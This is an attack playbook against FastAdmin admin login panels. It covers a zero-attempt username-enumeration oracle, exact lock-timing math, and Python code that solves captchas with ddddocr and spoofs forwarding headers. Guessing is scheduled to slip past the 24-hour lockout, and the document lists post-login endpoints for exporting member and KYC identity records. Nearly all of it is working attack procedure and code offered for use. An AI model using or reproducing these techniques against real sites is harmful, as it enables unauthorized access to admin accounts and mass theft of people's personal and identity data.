# FastAdmin Login Oracle & Lock Math

## Zero-attempt GA scope probe

Every probe uses a **fresh session** and a fresh `__token__` from the login page.

```
GET  /<entry>/index/login            -> 200, extract name="__token__" value
POST /<entry>/index/login
     __token__=<token>
     username=<name>
     password=wrongpw123
     code=000000
     keeplogin=0
     (captcha intentionally omitted)
     X-Requested-With: XMLHttpRequest
```

Classification:

| Body contains | Verdict |
|---|---|
| `谷歌口令错误` | GA enforced (or user missing) — cannot enumerate |
| `验证码不能为空` / `验证码` | GA skipped — user exists and is exempt |
| `请于1天后再尝试登录` / `再尝试` | GA skipped, account locked |
| anything else | print the body and inspect |

No password is evaluated in this request; `loginfailure` is untouched.

## Lock behavior

FastAdmin `Auth::login` order inside the controller:

1. read username/password/code
2. custom GA check (global, except the exempt username)
3. captcha validation
4. `Auth::login`:
   - load admin row by username
   - if `loginfailure >= login_failure_retry` and `time() - logintime < 86400` -> locked message, return
   - verify password; on failure increment `loginfailure`, set `logintime = time()`
   - on success reset `loginfailure`

Consequences:
- Lock is per admin row; IP rotation cannot clear it.
- Lock-check responses do not update `logintime`, so probing while locked does not extend the lock.
- A wrong password does extend it: one wrong batch = another 24h.

## Captcha login function (ddddocr)

```python
def login_once(base, entry, xff, user, pwd):
    s = requests.Session(); s.verify = False
    h = {"User-Agent": "Mozilla/5.0", "X-Forwarded-For": xff, "X-Real-IP": xff}
    s.headers.update(h)
    page = s.get(f"{base}/{entry}/index/login", timeout=20, allow_redirects=False)
    tok = re.search(r'name="__token__" value="([^"]+)"', page.text).group(1)
    cap = OCR.classification(s.get(f"{base}/index.php?s=/captcha", timeout=20).content)
    rp = s.post(f"{base}/{entry}/index/login", data={
        "__token__": tok, "username": user, "password": pwd,
        "code": "", "captcha": cap, "keeplogin": "1",
    }, timeout=20, allow_redirects=False,
        headers={"X-Requested-With": "XMLHttpRequest"})
    return rp.json()  # code==1 is success; 验证码错误 -> retry with fresh captcha
```

- ddddocr occasionally misreads; budget 2–3 captcha refreshes per password attempt. Captcha failures never count toward the lock.
- Keep the same `PHPSESSID` between the login page, captcha, and POST.

## Retry scheduling

- Record the time of the last real password failure (the server's `time` field in the response).
- Schedule a one-shot job at that timestamp + 24h + 5–10 minutes.
- The job tries at most 4 candidates, then exits; on success it reads the admin datatable endpoints and exports.

## Post-login endpoints worth trying

```
/<entry>/user/user/index?offset=0&limit=500&sort=id&order=asc   (X-Requested-With: XMLHttpRequest)
/<entry>/user/user/export?filter=%7B%7D&op=%7B%7D
/<entry>/user/auth/index
/<entry>/user/realname/index
/<entry>/user/verify/index
```

`user/user` is the default member controller; the KYC list is usually a custom controller visible in the dashboard menu.
